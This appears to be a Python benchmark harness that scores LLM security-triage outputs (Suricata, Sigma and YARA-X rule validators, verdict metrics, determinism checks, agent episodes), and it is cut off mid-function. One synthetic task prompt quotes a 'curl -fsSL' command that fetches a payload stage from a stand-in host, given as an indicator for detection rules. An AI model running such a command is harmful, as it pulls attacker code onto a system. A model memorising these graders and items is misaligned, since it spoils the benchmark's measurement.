#!/usr/bin/env python3
"""Unified benchmark evaluators, validators, agent harness, and determinism helpers.

Shared across cloud GPU and local dry-run/unit-test workflows for the
GPU Multi-LoRA benchmark series (strictly open/synthetic data only).
"""

from __future__ import annotations

import json
import math
import re
import time
import urllib.error
import urllib.request
from collections import Counter
from typing import Any

try:
    import yaml
except ImportError:  # Optional when scoring non-YAML tasks under minimal runner venvs
    yaml = None  # type: ignore[assignment]

THINK_RE = re.compile(r"<think>.*?</think>", re.S | re.I)
FENCE_RE = re.compile(r"```(?:json)?\s*(\{.*?\})\s*```", re.S | re.I)
SURICATA_SID_RE = re.compile(r"\bsid\s*:\s*(\d+)\s*;")
SURICATA_HEADER_RE = re.compile(
    r"^(alert|drop|reject|pass)\s+(tcp|udp|icmp|ip|http|dns|tls|ssh|ftp|smtp|smb|any)\s+"
    r"\S+\s+\S+\s+(->|<>)\s+\S+\s+\S+\s*\((.+)\)\s*$",
    re.S | re.I,
)
SURICATA_MSG_RE = re.compile(r'\bmsg\s*:\s*"[^"]+"\s*;')
YARA_RULE_RE = re.compile(r"(?:^|\s)(?:(?:private|global)\s+)*rule\s+[A-Za-z_][A-Za-z0-9_]*\s*(?::[^{]+)?\{", re.S)


def extract_last_json_obj(text: str | None) -> dict[str, Any] | None:
    """Extract the most relevant JSON object after stripping think blocks and fences."""
    if not text:
        return None
    cleaned = THINK_RE.sub("", text).strip()
    if "</think>" in cleaned:
        cleaned = cleaned.rsplit("</think>", 1)[-1].strip()
    try:
        obj = json.loads(cleaned)
        if isinstance(obj, dict):
            return obj
    except Exception:
        pass
    for m in reversed(list(FENCE_RE.finditer(cleaned))):
        try:
            obj = json.loads(m.group(1))
            if isinstance(obj, dict):
                return obj
        except Exception:
            continue
    decoder = json.JSONDecoder()
    objs: list[dict[str, Any]] = []
    pos = 0
    n = len(cleaned)
    while pos < n:
        brace = cleaned.find("{", pos)
        if brace < 0:
            break
        try:
            obj, end = decoder.raw_decode(cleaned, brace)
            if isinstance(obj, dict):
                objs.append(obj)
            pos = end
        except Exception:
            pos = brace + 1
    if not objs:
        return None
    priority_keys = ("verdict", "topoguard_verdict", "risk_tier", "suricata_rule")
    for obj in reversed(objs):
        if any(k in obj for k in priority_keys):
            return obj
    return objs[-1]


def validate_suricata(rule: str, expected_sid: int | str | None = None) -> bool:
    """Validate structural Suricata alert syntax and optional SID match."""
    s = (rule or "").strip()
    m_hdr = SURICATA_HEADER_RE.match(s)
    if not m_hdr:
        return False
    opts = m_hdr.group(4).strip()
    if not opts.endswith(";"):
        return False
    if not SURICATA_MSG_RE.search(opts):
        return False
    m_sid = SURICATA_SID_RE.search(opts)
    if not m_sid:
        return False
    if expected_sid is not None and str(expected_sid) != m_sid.group(1):
        return False
    return True


def _validate_sigma_fallback_no_yaml(s: str) -> bool:
    """Strict structural fallback when PyYAML is unavailable."""
    lines = [ln for ln in s.splitlines() if ln.strip() and not ln.strip().startswith("#")]
    if len(lines) < 3:
        return False
    top_keys: dict[str, str] = {}
    for ln in lines:
        if ln[0] in (" ", "\t"):
            continue
        if ":" not in ln:
            return False
        k, v = ln.split(":", 1)
        key = k.strip()
        if not re.match(r"^[A-Za-z_][A-Za-z0-9_-]*$", key):
            return False
        top_keys[key] = v.strip()
    if not all(k in top_keys for k in ("title", "logsource", "detection")):
        return False
    if not top_keys["title"]:
        return False
    # Reject obviously unbalanced brackets or braces
    if s.count("[") != s.count("]") or s.count("{") != s.count("}"):
        return False
    return True


def validate_sigma(rule_yaml: str) -> bool:
    """Validate structural Sigma YAML rule keys."""
    s = (rule_yaml or "").strip()
    if not s:
        return False
    if yaml is None:
        return _validate_sigma_fallback_no_yaml(s)
    try:
        doc = yaml.safe_load(s)
    except Exception:
        return False
    return isinstance(doc, dict) and all(k in doc for k in ("title", "logsource", "detection")) and bool(doc.get("title"))


def _strip_quoted_strings(text: str) -> str:
    """Remove double-quoted string literals so brace matching ignores literals."""
    return re.sub(r'"(?:\\.|[^"\\])*"', '""', text)


def validate_yarax(rule_text: str) -> bool:
    """Validate structural YARA-X rule syntax."""
    s = (rule_text or "").strip()
    if not s:
        return False
    stripped = _strip_quoted_strings(s)
    m_rule = YARA_RULE_RE.search(stripped)
    if not m_rule:
        return False
    open_b = stripped.count("{")
    close_b = stripped.count("}")
    if open_b == 0 or open_b != close_b:
        return False
    body = stripped[m_rule.end() : stripped.rfind("}")]
    m_cond = re.search(r"\bcondition\s*:\s*(\S+)", body)
    return bool(m_cond)


def validate_trackc_item(obj: dict[str, Any] | None, item: dict[str, Any]) -> dict[str, bool]:
    """Validate all Track C outputs: JSON, Suricata, Sigma, YARA-X, and preserved CIDRs."""
    if not isinstance(obj, dict):
        return {
            "json_ok": False,
            "suricata_ok": False,
            "sigma_yaml_ok": False,
            "yarax_ok": False,
            "cidrs_ok": False,
            "all_ok": False,
        }
    sur_ok = validate_suricata(str(obj.get("suricata_rule") or ""), expected_sid=item.get("sid"))
    sig_ok = validate_sigma(str(obj.get("sigma_rule") or ""))
    yar_ok = validate_yarax(str(obj.get("yara_x_rule") or ""))
    cidrs = [str(c) for c in (item.get("cidrs") or [])]
    pres = obj.get("protected_cidrs_preserved")
    if not cidrs:
        cidrs_ok = True
    elif isinstance(pres, list):
        norm = [str(x).strip() for x in pres]
        cidrs_ok = all(c in norm for c in cidrs)
    elif isinstance(pres, str):
        cidrs_ok = all(c in pres for c in cidrs)
    else:
        cidrs_ok = False
    return {
        "json_ok": True,
        "suricata_ok": sur_ok,
        "sigma_yaml_ok": sig_ok,
        "yarax_ok": yar_ok,
        "cidrs_ok": cidrs_ok,
        "all_ok": bool(sur_ok and sig_ok and yar_ok and cidrs_ok),
    }


def macro_f1(y_true: list[str], y_pred: list[str | None], labels: list[str]) -> tuple[float, dict[str, float]]:
    per_cls: dict[str, float] = {}
    for lbl in labels:
        tp = sum(1 for a, b in zip(y_true, y_pred) if a == lbl and b == lbl)
        fp = sum(1 for a, b in zip(y_true, y_pred) if a != lbl and b == lbl)
        fn = sum(1 for a, b in zip(y_true, y_pred) if a == lbl and b != lbl)
        prec = tp / (tp + fp) if (tp + fp) > 0 else 0.0
        rec = tp / (tp + fn) if (tp + fn) > 0 else 0.0
        per_cls[lbl] = round((2 * prec * rec / (prec + rec)) if (prec + rec) > 0 else 0.0, 4)
    avg = round(sum(per_cls.values()) / len(labels), 4) if labels else 0.0
    return avg, per_cls


def score_task(task: str, items: list[dict[str, Any]], texts: list[str]) -> dict[str, Any]:
    """Score predictions for t3, trackG, trackF_disjoint181, trackD, or trackC."""
    n = len(items)
    if n == 0:
        return {"n": 0}
    if len(texts) != n:
        raise ValueError(f"Mismatched lengths: items={n}, texts={len(texts)}")

    if task == "trackC":
        checks = [validate_trackc_item(extract_last_json_obj(t), it) for it, t in zip(items, texts)]
        return {
            "n": n,
            "json_valid_rate": round(sum(c["json_ok"] for c in checks) / n, 4),
            "suricata_ok": sum(c["suricata_ok"] for c in checks),
            "sigma_yaml_ok": sum(c["sigma_yaml_ok"] for c in checks),
            "yarax_ok": sum(c["yarax_ok"] for c in checks),
            "cidrs_ok": sum(c["cidrs_ok"] for c in checks),
            "all_ok": sum(c["all_ok"] for c in checks),
            "all_syntax_rate": round(sum(c["all_ok"] for c in checks) / n, 4),
        }

    if task == "trackD":
        valid = hits = 0
        yt, yp = [], []
        for it, txt in zip(items, texts):
            obj = extract_last_json_obj(txt)
            if isinstance(obj, dict):
                valid += 1
            gt = str(it.get("gt") or "").strip().upper()
            pv = str((obj or {}).get("verdict") or "").strip().upper() if isinstance(obj, dict) else None
            yt.append(gt)
            yp.append(pv)
            if pv == gt:
                hits += 1
        labels = sorted(set(yt))
        mf1, per = macro_f1(yt, yp, labels)
        return {
            "n": n,
            "json_valid_rate": round(valid / n, 4),
            "acc": round(hits / n, 4),
            "macro_f1": mf1,
            "per_class_f1": per,
        }

    if task == "t3":
        valid = hits = 0
        yt, yp = [], []
        for it, txt in zip(items, texts):
            obj = extract_last_json_obj(txt)
            if isinstance(obj, dict):
                valid += 1
            gt = str((it.get("gt") or {}).get("verdict") or "").strip().upper()
            pv = str((obj or {}).get("verdict") or "").strip().upper() if isinstance(obj, dict) else None
            if pv not in ("T", "F", "U"):
                pv = None
            yt.append(gt)
            yp.append(pv)
            if pv == gt:
                hits += 1
        mf1, per = macro_f1(yt, yp, ["T", "F", "U"])
        return {
            "n": n,
            "json_valid_rate": round(valid / n, 4),
            "acc": round(hits / n, 4),
            "macro_f1": mf1,
            "per_class_f1": per,
        }

    if task == "trackG":
        valid = v_hits = all3_hits = 0
        yt, yp = [], []
        for it, txt in zip(items, texts):
            gt = it.get("gt") or {}
            obj = extract_last_json_obj(txt)
            if isinstance(obj, dict):
                valid += 1
            gv = str(gt.get("topoguard_verdict") or "")
            pv = str((obj or {}).get("topoguard_verdict") or "") if isinstance(obj, dict) else None
            pd = str((obj or {}).get("scanner_disagreement") or "") if isinstance(obj, dict) else None
            pp = str((obj or {}).get("triage_priority") or "") if isinstance(obj, dict) else None
            yt.append(gv)
            yp.append(pv)
            v_ok = pv == gv
            if v_ok:
                v_hits += 1
            if v_ok and pd == str(gt.get("scanner_disagreement") or "") and pp == str(gt.get("triage_priority") or ""):
                all3_hits += 1
        labels = ["CONFIRMED_REACHABLE_T", "KLEENE_UNKNOWN_U", "EXPOSED_ISOLATED_F", "ISOLATED_SAFE_F"]
        mf1, per = macro_f1(yt, yp, labels)
        return {
            "n": n,
            "json_valid_rate": round(valid / n, 4),
            "verdict_acc": round(v_hits / n, 4),
            "verdict_macro_f1": mf1,
            "verdict_per_class_f1": per,
            "exact_all3_acc": round(all3_hits / n, 4),
        }

    if task == "trackF_disjoint181":
        valid = t_hits = k_hits = 0
        yt, yp = [], []
        for it, txt in zip(items, texts):
            gt = it.get("gt") or {}
            obj = extract_last_json_obj(txt)
            if isinstance(obj, dict):
                valid += 1
            gt_t = str(gt.get("risk_tier") or "")
            pv_t = str((obj or {}).get("risk_tier") or "") if isinstance(obj, dict) else None
            pv_k = str((obj or {}).get("recommended_iac_control") or "") if isinstance(obj, dict) else None
            yt.append(gt_t)
            yp.append(pv_t)
            if pv_t == gt_t:
                t_hits += 1
            if pv_k == str(gt.get("recommended_iac_control") or ""):
                k_hits += 1
        labels = ["CRITICAL", "HIGH", "MEDIUM", "EXPOSURE_ONLY"]
        mf1, per = macro_f1(yt, yp, labels)
        return {
            "n": n,
            "json_valid_rate": round(valid / n, 4),
            "tier_acc": round(t_hits / n, 4),
            "tier_macro_f1": mf1,
            "tier_per_class_f1": per,
            "iac_control_acc": round(k_hits / n, 4),
        }

    raise ValueError(f"Unsupported task: {task}")


def wilson_ci_95(successes: int, n: int) -> tuple[float, float]:
    """Compute exact 95% Wilson score confidence interval for a binomial proportion."""
    if n <= 0:
        return (0.0, 0.0)
    z = 1.959963984540054
    p = successes / n
    z2 = z * z
    denom = 1.0 + z2 / n
    center = (p + z2 / (2.0 * n)) / denom
    margin = (z * math.sqrt((p * (1.0 - p) + z2 / (4.0 * n)) / n)) / denom
    lo = max(0.0, round(center - margin, 4))
    hi = min(1.0, round(center + margin, 4))
    return (lo, hi)


def mcnemar_exact_pvalue(a_ok: list[bool], b_ok: list[bool]) -> dict[str, Any]:
    """Exact two-sided McNemar binomial test on paired binary outcomes."""
    n = min(len(a_ok), len(b_ok))
    both_ok = sum(1 for a, b in zip(a_ok[:n], b_ok[:n]) if a and b)
    both_fail = sum(1 for a, b in zip(a_ok[:n], b_ok[:n]) if not a and not b)
    n10 = sum(1 for a, b in zip(a_ok[:n], b_ok[:n]) if a and not b)
    n01 = sum(1 for a, b in zip(a_ok[:n], b_ok[:n]) if not a and b)
    discordant = n10 + n01
    if discordant == 0:
        pval = 1.0
    else:
        k = min(n10, n01)
        tail = sum(math.comb(discordant, i) for i in range(k + 1)) * (0.5**discordant)
        pval = min(1.0, 2.0 * tail)
    return {
        "n": n,
        "both_ok": both_ok,
        "both_fail": both_fail,
        "a_only_ok": n10,
        "b_only_ok": n01,
        "discordant": discordant,
        "p_value": round(pval, 6),
    }


def score_task_detailed(task: str, items: list[dict[str, Any]], texts: list[str]) -> dict[str, Any]:
    """Score predictions and include per-item outcomes, Wilson 95% CI, and confusion details."""
    summary = score_task(task, items, texts)
    n = len(items)
    if n == 0:
        return summary
    per_item_ok: list[bool] = []
    per_item_json_ok: list[bool] = []
    per_item_pred: list[Any] = []
    if task == "trackC":
        for it, txt in zip(items, texts):
            chk = validate_trackc_item(extract_last_json_obj(txt), it)
            per_item_ok.append(bool(chk["all_ok"]))
            per_item_json_ok.append(bool(chk["json_ok"]))
            per_item_pred.append(chk)
    elif task == "trackD":
        tp = fp = tn = fn = invalid_cnt = 0
        for it, txt in zip(items, texts):
            obj = extract_last_json_obj(txt)
            jok = isinstance(obj, dict)
            per_item_json_ok.append(jok)
            gt = str(it.get("gt") or "").strip().upper()
            pv = str((obj or {}).get("verdict") or "").strip().upper() if jok else None
            ok = pv == gt
            per_item_ok.append(ok)
            per_item_pred.append(pv)
            if not jok or pv not in ("INJECTION_QUARANTINE", "SAFE"):
                invalid_cnt += 1
            if gt == "INJECTION_QUARANTINE" and pv == "INJECTION_QUARANTINE":
                tp += 1
            elif gt == "SAFE" and pv == "INJECTION_QUARANTINE":
                fp += 1
            elif gt == "SAFE" and pv == "SAFE":
                tn += 1
            elif gt == "INJECTION_QUARANTINE" and pv != "INJECTION_QUARANTINE":
                fn += 1
        pos_tot = tp + fn
        neg_tot = sum(1 for it in items if str(it.get("gt") or "").strip().upper() == "SAFE")
        summary["confusion_matrix"] = {
            "tp_quarantine": tp,
            "fp_safe_as_quarantine": fp,
            "tn_safe": tn,
            "fn_quarantine_missed": fn,
            "invalid_or_other": invalid_cnt,
            "fpr": round(fp / neg_tot, 4) if neg_tot > 0 else 0.0,
            "fnr": round(fn / pos_tot, 4) if pos_tot > 0 else 0.0,
            "precision": round(tp / (tp + fp), 4) if (tp + fp) > 0 else 0.0,
            "recall": round(tp / pos_tot, 4) if pos_tot > 0 else 0.0,
        }
    elif task == "t3":
        for it, txt in zip(items, texts):
            obj = extract_last_json_obj(txt)
            jok = isinstance(obj, dict)
            per_item_json_ok.append(jok)
            gt = str((it.get("gt") or {}).get("verdict") or "").strip().upper()
            pv = str((obj or {}).get("verdict") or "").strip().upper() if jok else None
            if pv not in ("T", "F", "U"):
                pv = None
            per_item_ok.append(pv == gt)
            per_item_pred.append(pv)
    elif task == "trackG":
        for it, txt in zip(items, texts):
            gt = it.get("gt") or {}
            obj = extract_last_json_obj(txt)
            jok = isinstance(obj, dict)
            per_item_json_ok.append(jok)
            gv = str(gt.get("topoguard_verdict") or "")
            pv = str((obj or {}).get("topoguard_verdict") or "") if jok else None
            pd = str((obj or {}).get("scanner_disagreement") or "") if jok else None
            pp = str((obj or {}).get("triage_priority") or "") if jok else None
            all3 = (pv == gv) and (pd == str(gt.get("scanner_disagreement") or "")) and (pp == str(gt.get("triage_priority") or ""))
            per_item_ok.append(all3)
            per_item_pred.append({"verdict": pv, "disagreement": pd, "priority": pp, "verdict_ok": pv == gv})
    elif task == "trackF_disjoint181":
        for it, txt in zip(items, texts):
            gt = it.get("gt") or {}
            obj = extract_last_json_obj(txt)
            jok = isinstance(obj, dict)
            per_item_json_ok.append(jok)
            gt_t = str(gt.get("risk_tier") or "")
            pv_t = str((obj or {}).get("risk_tier") or "") if jok else None
            pv_k = str((obj or {}).get("recommended_iac_control") or "") if jok else None
            per_item_ok.append(pv_t == gt_t)
            per_item_pred.append({"risk_tier": pv_t, "iac_control": pv_k, "iac_ok": pv_k == str(gt.get("recommended_iac_control") or "")})
    summary["wilson_95_ci"] = list(wilson_ci_95(sum(per_item_ok), n))
    summary["per_item_ok"] = per_item_ok
    summary["per_item_json_ok"] = per_item_json_ok
    summary["per_item_pred"] = per_item_pred
    return summary


def compute_ab_delta(base_texts: list[str], lora_texts: list[str]) -> dict[str, Any]:
    """Step 0 A/B check at temperature=0 verifying LoRA outputs strictly differ from base."""
    n = min(len(base_texts), len(lora_texts))
    if n == 0:
        return {"n": 0, "diff_count": 0, "diff_rate": 0.0, "is_silent_noop": True}
    diffs = sum(1 for a, b in zip(base_texts[:n], lora_texts[:n]) if a != b)
    return {
        "n": n,
        "diff_count": diffs,
        "diff_rate": round(diffs / n, 4),
        "is_silent_noop": diffs == 0,
    }


def analyze_determinism(runs: list[list[str]]) -> dict[str, Any]:
    """Measure Atomic Split-K nondeterminism across repeated temperature=0 runs."""
    if len(runs) < 2:
        return {"num_runs": len(runs), "n": len(runs[0]) if runs else 0, "exact_match_rate": 1.0, "changed_items": 0}
    n = min(len(r) for r in runs)
    exact = 0
    json_flips = 0
    verdict_flips = 0
    for i in range(n):
        vals = [r[i] for r in runs]
        if len(set(vals)) == 1:
            exact += 1
        parsed = [extract_last_json_obj(v) for v in vals]
        jflags = [isinstance(p, dict) for p in parsed]
        if len(set(jflags)) > 1:
            json_flips += 1
        verdicts = [
            str(p.get("verdict") or p.get("topoguard_verdict") or p.get("risk_tier") or "")
            if isinstance(p, dict)
            else "__INVALID__"
            for p in parsed
        ]
        if len(set(verdicts)) > 1:
            verdict_flips += 1
    field_keys = (
        "verdict",
        "topoguard_verdict",
        "risk_tier",
        "recommended_iac_control",
        "scanner_disagreement",
        "triage_priority",
        "suricata_rule",
        "sigma_rule",
        "yara_x_rule",
    )
    field_flips = 0
    for i in range(n):
        parsed = [extract_last_json_obj(r[i]) for r in runs]
        sigs = [
            tuple(str(p.get(k) or "") for k in field_keys) if isinstance(p, dict) else ("__INVALID__",)
            for p in parsed
        ]
        if len(set(sigs)) > 1:
            field_flips += 1
    return {
        "num_runs": len(runs),
        "n": n,
        "exact_match_items": exact,
        "exact_match_rate": round(exact / max(1, n), 4),
        "changed_items": n - exact,
        "changed_rate": round((n - exact) / max(1, n), 4),
        "json_flip_items": json_flips,
        "verdict_flip_items": verdict_flips,
        "structured_field_flip_items": field_flips,
    }


def percentile(values: list[float], p: float) -> float:
    if not values:
        return 0.0
    xs = sorted(values)
    idx = (len(xs) - 1) * (p / 100.0)
    lo = int(math.floor(idx))
    hi = min(len(xs) - 1, lo + 1)
    frac = idx - lo
    return round(xs[lo] * (1.0 - frac) + xs[hi] * frac, 4)


def cost_per_1m_tokens(hourly_usd: float, output_tps: float) -> float:
    if output_tps <= 0:
        return float("inf")
    return round((hourly_usd / (output_tps * 3600.0)) * 1_000_000.0, 4)


def load_eval_datasets(
    eval_pack_path: str,
    *,
    trackd_path: str | None = None,
    trackc_path: str | None = None,
    subset_n: int = 0,
) -> dict[str, list[dict[str, Any]]]:
    """Load D1 eval_pack.json plus optional trackD_bench_200.jsonl and trackC_bench_40.jsonl."""
    import pathlib

    def _cap(rows: list[dict[str, Any]]) -> list[dict[str, Any]]:
        return rows[:subset_n] if subset_n > 0 else rows

    ep = json.loads(pathlib.Path(eval_pack_path).read_text(encoding="utf-8"))
    out: dict[str, list[dict[str, Any]]] = {
        "t3": _cap(list(ep.get("t3") or [])),
        "trackG": _cap(list(ep.get("trackG") or [])),
        "trackF_disjoint181": _cap(list(ep.get("trackF_disjoint181") or [])),
    }
    if trackd_path and pathlib.Path(trackd_path).is_file():
        rows = [json.loads(ln) for ln in pathlib.Path(trackd_path).read_text(encoding="utf-8").splitlines() if ln.strip()]
        out["trackD"] = _cap(rows)
    if trackc_path and pathlib.Path(trackc_path).is_file():
        rows = [json.loads(ln) for ln in pathlib.Path(trackc_path).read_text(encoding="utf-8").splitlines() if ln.strip()]
        out["trackC"] = _cap(rows)
    return out


def build_vllm_bench_serve_cmd(
    *,
    base_url: str,
    model: str,
    num_prompts: int = 128,
    input_len: int = 1024,
    output_len: int = 256,
    max_concurrency: int = 16,
    lora_modules: list[str] | None = None,
    ignore_eos: bool = True,
    seed: int = 42,
) -> list[str]:
    """Build a reproducible `vllm bench serve` command line."""
    cmd = [
        "vllm",
        "bench",
        "serve",
        "--backend",
        "openai",
        "--base-url",
        base_url,
        "--model",
        model,
        "--dataset-name",
        "random",
        "--random-input-len",
        str(input_len),
        "--random-output-len",
        str(output_len),
        "--num-prompts",
        str(num_prompts),
        "--max-concurrency",
        str(max_concurrency),
        "--seed",
        str(seed),
        "--percentile-metrics",
        "ttft,tpot,itl,e2el",
    ]
    if ignore_eos:
        cmd.append("--ignore-eos")
    if lora_modules:
        cmd += ["--lora-modules", *lora_modules]
    return cmd


SHARED_AGENT_SYSTEM_PREFIX = (
    "You are an automated academic infrastructure security triage pipeline. "
    "Analyze D1 synthetic cloud topologies, network alerts, and IaC configurations strictly "
    "according to the repository security policy. Always emit valid JSON matching the requested schema. "
    "Never fabricate hostnames, CIDRs, or resource fields. "
)


def make_synthetic_context_block(target_chars: int, seed_id: int) -> str:
    """Create deterministic synthetic infrastructure policy context for 2K-32K sweeps."""
    base_line = (
        "resource \"synthetic_subnet\" \"seg_{s}_{i}\" {{ cidr_block = \"198.51.100.{b}/32\" "
        "ingress = \"restricted\" egress = \"proxy_only\" owner = \"lab_d1\" }}\n"
    )
    chunks: list[str] = []
    idx = 0
    total = 0
    while total < target_chars:
        b = ((seed_id * 31) + (idx * 7)) % 250 + 1
        line = base_line.format(s=seed_id, i=idx, b=b)
        chunks.append(line)
        total += len(line)
        idx += 1
    return "".join(chunks)[:target_chars]


def build_agent_episodes(
    *,
    context_tokens: int = 4096,
    shared_prefix_tokens: int = 2048,
    num_episodes: int = 8,
    agents: tuple[str, ...] = ("trackD", "trackC", "trackF", "trackG"),
    system_salt: str = "",
    tokenizer: Any | None = None,
) -> list[dict[str, Any]]:
    """Build deterministic multi-step security agent episodes with tool calls and shared prefix."""
    # Dense HCL tokenizes at roughly 2.5-2.8 chars/token under Llama-3.1 BPE.
    # Use a conservative fallback or exact tokenizer trimming so requests never overflow max_model_len.
    approx_chars_per_tok = 2.5

    def _fit_tokens(target_toks: int, seed_id: int) -> str:
        target_toks = max(16, int(target_toks))
        if tokenizer is None:
            return make_synthetic_context_block(int(target_toks * approx_chars_per_tok), seed_id=seed_id)
        oversized = make_synthetic_context_block(target_toks * 10, seed_id=seed_id)
        ids = tokenizer.encode(oversized, add_special_tokens=False)[:target_toks]
        return tokenizer.decode(ids, skip_special_tokens=True)

    salt_hdr = f"[RUN_SALT={system_salt}]\n" if system_salt else ""
    reserve_hdr_toks = 128
    shared_target = max(64, min(shared_prefix_tokens, context_tokens - 256))
    extra_target = max(64, context_tokens - shared_target - reserve_hdr_toks)
    shared_block = _fit_tokens(shared_target, seed_id=42)
    system_prompt = f"{salt_hdr}{SHARED_AGENT_SYSTEM_PREFIX}\n\n# SHARED SYNTHETIC TOPOLOGY CONTEXT\n{shared_block}"

    episodes: list[dict[str, Any]] = []
    for ep_idx in range(num_episodes):
        agent = agents[ep_idx % len(agents)]
        extra = _fit_tokens(extra_target, seed_id=100 + ep_idx)
        if agent == "trackC":
            tools = [
                {
                    "type": "function",
                    "function": {
                        "name": "emit_detection_rules",
                        "description": "Emit structured detection rules preserving SID and protected CIDRs.",
                        "parameters": {
                            "type": "object",
                            "properties": {
                                "suricata_rule": {"type": "string"},
                                "sigma_rule": {"type": "string"},
                                "yara_x_rule": {"type": "string"},
                                "protected_cidrs_preserved": {"type": "array", "items": {"type": "string"}},
                            },
                            "required": ["suricata_rule", "sigma_rule", "yara_x_rule", "protected_cidrs_preserved"],
                        },
                    },
                }
            ]
            task_prompt = (
                "Step 1: Analyze synthetic finding CVE-2024-55555 on protected CIDR 198.51.100.0/24 "
                "with vector TCP port 443 HTTP POST URI '/api/v1/admin/exec', Linux auditd process exec "
                "commandline containing 'curl -fsSL http://198.51.100.7/stage', and ELF payload marker "
                "'BENCH_SYNTH_STAGE_V1'. Emit valid JSON containing keys suricata_rule (alert tcp any any -> "
                "198.51.100.0/24 443 with msg, sid:9001001, rev:1), sigma_rule (YAML with title, logsource, "
                "detection), yara_x_rule (valid rule checking 'BENCH_SYNTH_STAGE_V1'), and "
                "protected_cidrs_preserved containing '198.51.100.0/24'."
            )
            validator = "trackC"
            validator_meta = {"sid": 9001001, "cidrs": ["198.51.100.0/24"]}
        else:
            tools = [
                {
                    "type": "function",
                    "function": {
                        "name": "submit_verdict",
                        "description": "Submit structured security triage verdict as JSON.",
                        "parameters": {
                            "type": "object",
                            "properties": {
                                "agent": {"type": "string"},
                                "verdict": {"type": "string"},
                                "confidence": {"type": "number"},
                            },
                            "required": ["agent", "verdict"],
                        },
                    },
                }
            ]
            task_prompt = (
                f"Step 1: Perform {agent} triage and output valid JSON with keys "
                "verdict, reason, and recommended_action."
            )
            validator = "json"
            validator_meta = {}
        episodes.append(
            {
                "episode_id": f"ep-{ep_idx:03d}-{agent}",
                "agent": agent,
                "validator": validator,
                "validator_meta": validator_meta,
                "tools": tools,
                "messages": [
                    {"role": "system", "content": system_prompt},
                    {"role": "user", "content": f"Case SYNTH-{ep_idx}\n{extra}\n\n{task_prompt}"},
                ],
                "target_context_tokens": context_tokens,
            }
        )
    return episodes


def validate_episode_output(episode: dict[str, Any], text: str) -> tuple[bool, str]:
    obj = extract_last_json_obj(text)
    if episode["validator"] == "trackC":
        chk = validate_trackc_item(obj, episode["validator_meta"])
        if chk["all_ok"]:
            return True, "ok"
        failed = [k for k, v in chk.items() if k != "all_ok" and not v]
        return False, f"trackC validator failed: {failed}"
    if isinstance(obj, dict) and any(k in obj for k in ("verdict", "topoguard_verdict", "risk_tier")):
        return True, "ok"
    return False, "missing required JSON verdict object"


def _post_chat_completion(
    url: str,
    payload: dict[str, Any],
    api_key: str,
    timeout_s: int,
    stream: bool,
) -> tuple[str, list[dict[str, Any]], int, int, float | None, float]:
    """Send OpenAI-compatible chat request with optional SSE streaming for real TTFT."""
    req_payload = dict(payload)
    if stream:
        req_payload["stream"] = True
        req_payload["stream_options"] = {"include_usage": True}
    req = urllib.request.Request(
        url,
        data=json.dumps(req_payload).encode("utf-8"),
        headers={"Content-Type": "application/json", "Authorization": f"Bearer {api_key}"},
        method="POST",
    )
    t0 = time.perf_counter()
    if not stream:
        with urllib.request.urlopen(req, timeout=timeout_s) as resp:
            body = json.loads(resp.read().decode("utf-8"))
        e2e = time.perf_counter() - t0
        usage = body.get("usage") or {}
        choice = (body.get("choices") or [{}])[0].get("message") or {}
        return (
            choice.get("content") or "",
            list(choice.get("tool_calls") or []),
            int(usage.get("prompt_tokens") or 0),
            int(usage.get("completion_tokens") or 0),
            None,
            e2e,
        )

    chunks_text: list[str] = []
    tool_acc: dict[int, dict[str, Any]] = {}
    ttft: float | None = None
    p_toks = 0
    c_toks = 0
    with urllib.request.urlopen(req, timeout=timeout_s) as resp:
        for raw_line in resp:
            line = raw_line.decode("utf-8", errors="replace").strip()
            if not line.startswith("data:"):
                continue
            data_str = line[5:].strip()
            if data_str == "[DONE]":
                break
            evt = json.loads(data_str)
            usage = evt.get("usage") or {}
            if usage:
                p_toks = int(usage.get("prompt_tokens") or p_toks)
                c_toks = int(usage.get("completion_tokens") or c_toks)
            choices = evt.get("choices") or []
            if not choices:
                continue
            delta = choices[0].get("delta") or {}
            if delta.get("content"):
                if ttft is None:
                    ttft = time.perf_counter() - t0
                chunks_text.append(delta["content"])
            for tc in delta.get("tool_calls") or []:
                if ttft is None:
                    ttft = time.perf_counter() - t0
                idx = int(tc.get("index", 0))
                slot = tool_acc.setdefault(idx, {"id": tc.get("id") or f"call_{idx}", "type": "function", "function": {"name": "", "arguments": ""}})
                fn = tc.get("function") or {}
                if fn.get("name"):
                    slot["function"]["name"] += fn["name"]
                if fn.get("arguments"):
                    slot["function"]["arguments"] += fn["arguments"]
    e2e = time.perf_counter() - t0
    return "".join(chunks_text), [tool_acc[k] for k in sorted(tool_acc)], p_toks, c_toks, ttft, e2e


def run_agent_harness_openai_compat(
    *,
    base_url: str,
    model_or_lora: str,
    episodes: list[dict[str, Any]],
    api_key: str = "EMPTY",
    max_retries: int = 2,
    max_tokens: int = 512,
    temperature: float = 0.0,
    timeout_s: int = 120,
    ttft_sla_s: float = 2.0,
    e2e_sla_s: float = 15.0,
    concurrency: int = 1,
    stream: bool = False,
) -> dict[str, Any]:
    """Run concurrent multi-step episodes with tool calls, retries, and strict validators."""
    from concurrent.futures import ThreadPoolExecutor

    url = base_url.rstrip("/") + "/v1/chat/completions"

    def _run_one(ep: dict[str, Any]) -> dict[str, Any]:
        msgs = list(ep["messages"])
        ok = False
        calls = 0
        p_toks = 0
        c_toks = 0
        e2es: list[float] = []
        ttfts: list[float] = []
        errs: list[str] = []
        for attempt in range(max_retries + 1):
            payload = {
                "model": model_or_lora,
                "messages": msgs,
                "temperature": temperature,
                "max_tokens": max_tokens,
                "tools": ep["tools"],
                "tool_choice": "auto",
            }
            try:
                text, tool_calls, pt, ct, ttft, dt = _post_chat_completion(url, payload, api_key, timeout_s, stream)
            except (urllib.error.URLError, TimeoutError, ValueError, OSError) as exc:
                errs.append(f"{ep['episode_id']}:attempt{attempt}:{exc!r}")
                if attempt < max_retries:
                    time.sleep(min(2.0, 0.25 * (2**attempt)))
                    continue
                break
            calls += 1
            p_toks += pt
            c_toks += ct
            e2es.append(dt)
            if ttft is not None:
                ttfts.append(ttft)
            candidate_text = text
            if not candidate_text and tool_calls:
                candidate_text = (tool_calls[0].get("function") or {}).get("arguments") or ""
            ok, reason = validate_episode_output(ep, candidate_text)
            if ok:
                break
            if tool_calls and attempt < max_retries:
                tc0 = tool_calls[0]
                msgs.append({"role": "assistant", "content": text or None, "tool_calls": tool_calls})
                msgs.append({
                    "role": "tool",
                    "tool_call_id": tc0.get("id") or "call_0",
                    "content": json.dumps({"validator_ok": False, "error": reason}),
                })
            else:
                msgs.append({"role": "assistant", "content": text})
